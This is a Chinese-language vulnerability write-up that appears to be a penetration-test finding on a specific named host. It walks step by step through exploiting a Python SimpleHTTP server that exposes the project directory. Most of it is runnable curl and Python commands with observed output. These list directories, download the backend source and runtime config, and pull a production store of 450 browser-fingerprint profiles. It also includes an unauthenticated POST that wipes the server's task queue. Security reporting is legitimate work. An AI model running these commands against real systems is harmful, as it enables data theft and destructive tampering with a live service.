# card.nerver.cc：Python SimpleHTTPRequestHandler 把项目根目录当 docroot 直出

> 归类：info-leak / 源码与运行时数据目录泄露
> 严重度：high（拿到生产指纹库整包 + 完整后端源码 + 运行时配置；未拿到数据库凭据与账号侧数据，故不到 critical）
> 两条通道：对外 `https://card.<domain>`（Caddy 反代 → 127.0.0.1:5601）与**明文源站 `http://<ORIGIN_IP>:5601`**（不经 Caddy，直接命中）

## 一句话结论

后端不是常规 Web 框架，而是 Python 标准库 `http.server.SimpleHTTPRequestHandler` 直接对外，`docroot` 指向**项目代码目录**，且 `allow_directory_listing` 未关。结果：

- `/standalone_core/` 可浏览，`server.py` / `standalone_flow.py` / `standalone_core/*.py` / `requirements.txt` 可匿名整份下载；
- **生产浏览器指纹库** `fingerprint_profiles.json`（450 条账号设备身份）及其 `.bak`（449 条）可整包下载；
- **运行时配置** `standalone_config.json` 可匿名读取，交出全部风控开关与上游地址生成器。

## 前置条件

- 目标 443 可达（Caddy 反代到 127.0.0.1:5601），或源站明文端口 :5601 公网可达。
- **零账号 / 零 Cookie / 零 Authorization / 零 Token**。
- 全程 `curl --noproxy '*'` **直连**。走本地代理或平台 mitm 代理会出现响应被改写、TLS EOF、代理错误页 —— 这是本类目标最常见的假阴性来源。
- 明文源站用 `http://`，不要硬套 `https://`（该端口不提供 TLS）。
- 本机 `python3`（只用于统计 JSON 条数，不需任何密钥）。

## 步骤 0：先证明后端是 SimpleHTTP（必做，不做这步后面全是误判）

```bash
H=https://card.<domain>
C="curl -sS -k --noproxy '*' -A '$UA' -m 20"

$C -D - -o /dev/null "$H/health"
$C "$H/health"
```

命中判据：

```
HTTP/2 200
Server: SimpleHTTP/0.6 Python/3.12.13     ← 决定性指纹；经 Caddy 时另有 Via: 1.0 Caddy
...
{"ok": true, "service": "direct-bind-standalone", "port": 5601}
```

`Server: SimpleHTTP/0.6 Python/3.x` 是 Python 标准库 `http.server` 的固定署名，只有用 `SimpleHTTPRequestHandler` 才会出现。看到它就直接按「静态文件 = 源码树」的思路往下打。

## 步骤 1：目录浏览（主判据之一）

```bash
$C "$H/standalone_core/" | head -40
$C "$H/static/"          | head -20
$C "$H/standalone_core/__pycache__/" | head -20
```

期望：

```html
<title>Directory listing for /standalone_core/</title>
...
<li><a href="__init__.py">__init__.py</a></li>
<li><a href="card_payment.py">card_payment.py</a></li>
<li><a href="fingerprint_store.py">fingerprint_store.py</a></li>
<li><a href="ph_shortlink_extractor.py">ph_shortlink_extractor.py</a></li>
<li><a href="register_profile.py">register_profile.py</a></li>
```

`__pycache__/` 也能列（本例 5 个 `cpython-314.pyc`）—— 说明连编译缓存都没排除，进一步确认 docroot = 代码目录。

> 目录浏览必须带**尾斜杠**；不带会被 301 或落到路由。

## 步骤 2：源码整份匿名下载

```bash
for p in /server.py /standalone_flow.py /requirements.txt /standalone_config.json \
         /standalone_core/card_payment.py /standalone_core/register_profile.py \
         /standalone_core/fingerprint_store.py /standalone_core/ph_shortlink_extractor.py; do
  printf '%-46s ' "$p"
  $C -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' "$H$p"
done
```

本例实测（全部 200）：

| 路径 | 体积 | 关键内容 |
|---|---|---|
| `/server.py` | 15,870B | 完整路由表、`do_GET`/`do_POST` 全分支、`TASKS` 全局字典、`_safe_error` 脱敏规则；`do_POST` 首分支直接 `TASKS.clear()`（即 `/api/standalone-flow/tasks/clear` 的实现） |
| `/standalone_flow.py` | 30,435B | `_decode_claims()` **只做 `base64.urlsafe_b64decode`，无任何签名校验分支** —— 白盒确证同目标「JWT 只解码不验签」的根因；`validate_payload` 全量参数校验；`PLAN_OPTIONS` 含 plus/5x/20x |
| `/standalone_core/card_payment.py` | 82,868B | Stripe `setup_intents` 协议流全实现；硬编码两条 `pk_live_`（可发布密钥，属公开密钥但可定位 Stripe 账号）；`STRIPE_HCAPTCHA_SITE_KEY` |
| `/standalone_core/fingerprint_store.py` | 13,456B | `STORE_PATH = parents[1]/fingerprint_profiles.json`；`_save_store()` 原子写 + 自动 `.bak` 备份逻辑（解释了为什么有 `.bak` 可下） |
| `/standalone_core/register_profile.py` | 71,127B | 指纹 profile 生成器的字段全集定义 |
| `/standalone_core/ph_shortlink_extractor.py` | 53,984B | 短链提取 |
| `/requirements.txt` | 37B | `curl_cffi==0.15.0` / `requests>=2.32,<3`（→ 可推断出站请求走 TLS 指纹模拟） |
| `/standalone_config.json` | 662B | 见步骤 3b |

> 复现要点：先 `-o /dev/null -w '%{size_download} %{content_type}'` 看长度与类型，再整份取正文。只靠状态码 200 不够 —— SPA 兜底页也会 200。

## 步骤 3a（核心数据）：生产浏览器指纹库整包泄露

```bash
$C -o fp.json "$H/fingerprint_profiles.json"
python3 -c "import json;d=json.load(open('fp.json'));print('version=',d.get('version'),'accounts=',len(d.get('accounts',{})))"

$C -o fp.bak.json -w '%{http_code} %{size_download} %{content_type}\n' "$H/fingerprint_profiles.json.bak"
python3 -c "
import json
a=json.load(open('fp.json'))['accounts']; b=json.load(open('fp.bak.json'))['accounts']
print('cur=',len(a),'bak=',len(b),'only_in_bak=',len(set(b)-set(a)),'only_in_cur=',len(set(a)-set(b)))"
```

两次实测（同一个库，库是活的，条数会随业务增长 —— 判据看结构不看具体数字）：

| 时间 | `/fingerprint_profiles.json` | `.bak` | 差分 |
|---|---|---|---|
| 2026-11-11（Caddy 侧） | 200 / 841,726B / `application/json` / accounts=**436** | 200 / 839,795B / accounts=435 | only_in_bak=0 |
| 2026-11-12（明文源站 5601） | 200 / 868,756B / `application/json` / accounts=**450** / Last-Modified 2026-11-11 14:06:32 | 200 / 866,818B / **`application/octet-stream`** / accounts=449 | `.bak` 少 1 条、max updated_at 早 29 秒 = 上一版写前快照 |

结构：

```json
{"version":3,
 "accounts":{
   "<sha256(account_id)>":{
     "created_at":"...","updated_at":"...",
     "device_id":"<uuid>","fingerprint_id":"<16 hex>",
     "profile":"{…}"   // 序列化后的 47 字段设备身份
   }}}
```

`profile` 内每条含 **47 个可复用设备身份字段**：`mac_address`（实测 450 条互不相同）、`user_agent`、`chrome_full_version` / `chrome_major`、`tls_impersonate`（chrome145×233 / chrome146×217）、`tls_client_identifier`、`timezone_id` / `locale`、`resolution`（1920x1080 / 2560x1440 / 1366x768 等）、`cores` / `device_memory`、`webgl_vendor` / `webgl_renderer`、`canvas_mode` + `canvas_seed`、`audio_mode` + `audio_seed`、`client_rects_mode` + seed、`media_devices_mode` + seed、`speech_voices_mode` + seed、`sec_ch_ua`、`port_scan_protection`、`webrtc_mode`、`tls_features_disabled` 等。

`created_at` 跨度 2026-08-14 → 2026-11-11 ⇒ **近三个月持续写入的活库**，不是模板样本。

后果：拿到这 N 条即可**原样复刻完全同源的浏览器环境**（UA + MAC + TLS 指纹 + canvas/audio seed 成套），绕过设备一致性风控；`accounts` 的键是 `sha256(account_id)`，与库内账号一一对应，等于服务端下一次 `/api/fingerprint/allocate` 会发哪一组指纹可被离线预判。

**只统计条数与字段名，不要把 profile 里的具体设备值写进报告。**

## 步骤 3b：运行时配置面（含风控开关全交底）

```bash
$C "$H/standalone_config.json"
```

实测全文（662B，零凭据）：

```json
{"country":"PH","currency":"PHP","fingerprint_region":"US","bind_country":"US","bind_currency":"USD",
 "promo_campaign":"plus-1-month-free","reject_nonzero":false,"require_oaics":false,
 "strong_bind_direct":true,"captcha_provider":"local","same_browser_bind":false,"timeout":90,
 "preflight_cache_ttl":600,"coupon_diagnostic":false,"fast_verify":true,
 "address_generator":"https://addressgen.<tld>/api/v1/address?country_code=us&area_code=DE",
 "billing":{"name":"","line1":"","line2":"","city":"","state":"","postal_code":"","country":"","phone":""}}
```

敏感键名 grep（`password|passwd|secret|token|dsn|key|credential|proxy|endpoint|api`）→ **0 命中**，唯一外部地址是合成地址服务。
源码对齐：`standalone_flow.py:30 CONFIG_PATH = ROOT / "standalone_config.json"` ⇒ 这是运行时配置主体，不是备份残留。

## 步骤 4：阴性对照（必做，证明读点是白名单而非通配）

```bash
for p in /standalone_config.json.bak /standalone_config.json.tmp /fingerprint_profiles.json.tmp; do
  printf '%-40s ' "$p"; $C -o /dev/null -w '%{http_code} %{size_download}\n' "$H$p"
done
$C -o /dev/null -w 'root %{http_code} %{size_download} %{content_type}\n' "$H/"
```

本实例：三个 `.bak`/`.tmp` 全部 `404 / 335B`（SimpleHTTPRequestHandler 原生 `Error response / File not found`）；`/` → `200 / 8389B text/html` SPA 首页，**不回目录 listing**。
⇒ 命中的两个文件是真存在于 docroot 的白名单文件，排除「任何后缀都 200」的误报；同时确认目录索引在根上是关闭的，无第三读点。

## 步骤 5：同源零鉴权旁证（说明影响面，不构成本条主结论）

```bash
$C "$H/api/standalone/info"
$C -X POST -H 'Content-Type: application/json' -d '{}' "$H/api/standalone-flow/tasks/clear"
```

```
GET  /api/standalone/info → 200 {"ok":true,"service":"direct-bind-standalone","fingerprint_provider":"registration-profile",
                                 "fingerprint_sticky_per_account":true,"fingerprint_store_version":3,
                                 "fingerprint_batch_limit":500,"aligned_batch_limit":50,"task_count":27}
POST /api/standalone-flow/tasks/clear body {} → 200 {"ok":true}
```

后者在 `/server.py` 里是 `do_POST` 的首个分支，直接 `TASKS.clear()`，**无鉴权、无来源校验**，可抹掉他人排队/执行中的绑卡提链任务。属破坏性写操作，除取证外不要重复调用。

## 判据速查

| 观测 | 结论 |
|---|---|
| `Server: SimpleHTTP/0.6 Python/3.x` + `/health` 自报 service | 后端是 `http.server`，静态面即文件系统 |
| `GET /<dir>/` 200 且 `<title>Directory listing for ...` | 目录浏览开启，docroot 可枚举 |
| 源码路径 200 + `text/x-python` + 体积与列表一致 | 源码整份可下载（**必须看 content-type 与 bytes，不能只看 200**） |
| `/fingerprint_profiles.json` 200 + JSON 含 `accounts` 且非空 | 生产指纹库泄露成立 |
| `.bak` 也可下（Content-Type 可能变 `application/octet-stream`）且 key 集合高度重合 | 历史快照同样泄露，非临时缓存 |
| `/standalone_config.json` 200 + JSON，键为风控开关 | 运行时配置泄露成立 |
| 配置的 `.bak` / 两个 `.tmp` 均 404/335B | 读点是白名单 → 判据可信（阴性对照） |
| `/standalone_core/` 404、json 401·403、`accounts` 为空 | 本条不成立（证伪条件） |

## 常见失败原因（按排查顺序）

1. **走了代理** → `000` / TLS EOF / 代理错误页 / 响应被加壳。一律 `--noproxy '*'`；Python 用 `requests(trust_env=False, proxies={})`。
2. **明文端口套了 https** → 5601 只讲 HTTP，`https://IP:5601` 会握手失败，误判为"端口关了"。
3. **只看了状态码** → SPA / 网关兜底也回 200。必须同时校验 `content-type` 与 `size_download`，或直接在 body 里找 `<title>Directory listing`。
4. **路径大小写/尾斜杠**：目录浏览必须带**尾斜杠**（`/standalone_core/`）；不带斜杠会被 301 或走路由。
5. **把 `.bak` 当成主库**：先记 `accounts` 计数再对比 key 集合，别拿备份当现状；`.bak` 的 Content-Type 与正式不同属正常。
6. **看到 `.bak` 就以为后缀白名单全开**：一定要做 `.bak`/`.tmp` 阴性对照，否则会把"通配放行"和"真实存在文件"混为一谈。
7. **把"能读源码"直接升格成 command execution validation**：源码里只有 `pk_live_`（Stripe 可发布密钥，本身设计为公开）与 hCaptcha site key，没有 `sk_live_`、没有数据库口令（配置里 `project_database=false`）。如实定 high，别吹成 critical。

## 影响与边界

- 已达成：全量后端源码 + 运行时配置 + 生产设备指纹库（450 条 + 449 条历史快照）。
- 源码价值：把同目标「JWT 只解码不验签」从黑盒观察变成白盒确证（`_decode_claims()` 无验签分支），并交出完整内部路由与校验边界，可直接据此构造绕过。
- 数据价值：指纹分配池全量可见 ⇒ 下一次 allocate 发哪一组可离线预判，且可离线复刻同源浏览器/TLS 环境，直接削弱绑卡提链的风控隔离。
- 明确不是：不是 DB DSN 落点（两文件 0 个 `password`/`dsn`/`mysql://`），不是账号凭据落点（0 个 `token`/`api_key`/邮箱）。
- 未达成：未取得数据库凭据、未取得任何上游账号侧数据、未拿到后台管理权限 → **不定 critical**。

## 关联条目（同目标，别的利用点，本条不重复）

- `card-nerver-fingerprint-address-unauth-alg-none-jwt`：指纹签发 / DE 地址接口零鉴权 + `alg=none` 自签（本条为其**白盒根因**）。
- `card-nerver-fingerprint-store-anon-write-sha256-key-poisonin`：同一 `fingerprint_profiles.json` 匿名**可写** + 条目键可预测（本条为其"可读"侧根因，二者合起来是完整的读写面）。
- `card-nerver-quick-checkout-batch-proxy-pool-server-side request validation`：`quick-checkout-batch` 请求体代理池 → 服务端出站 server-side request validation。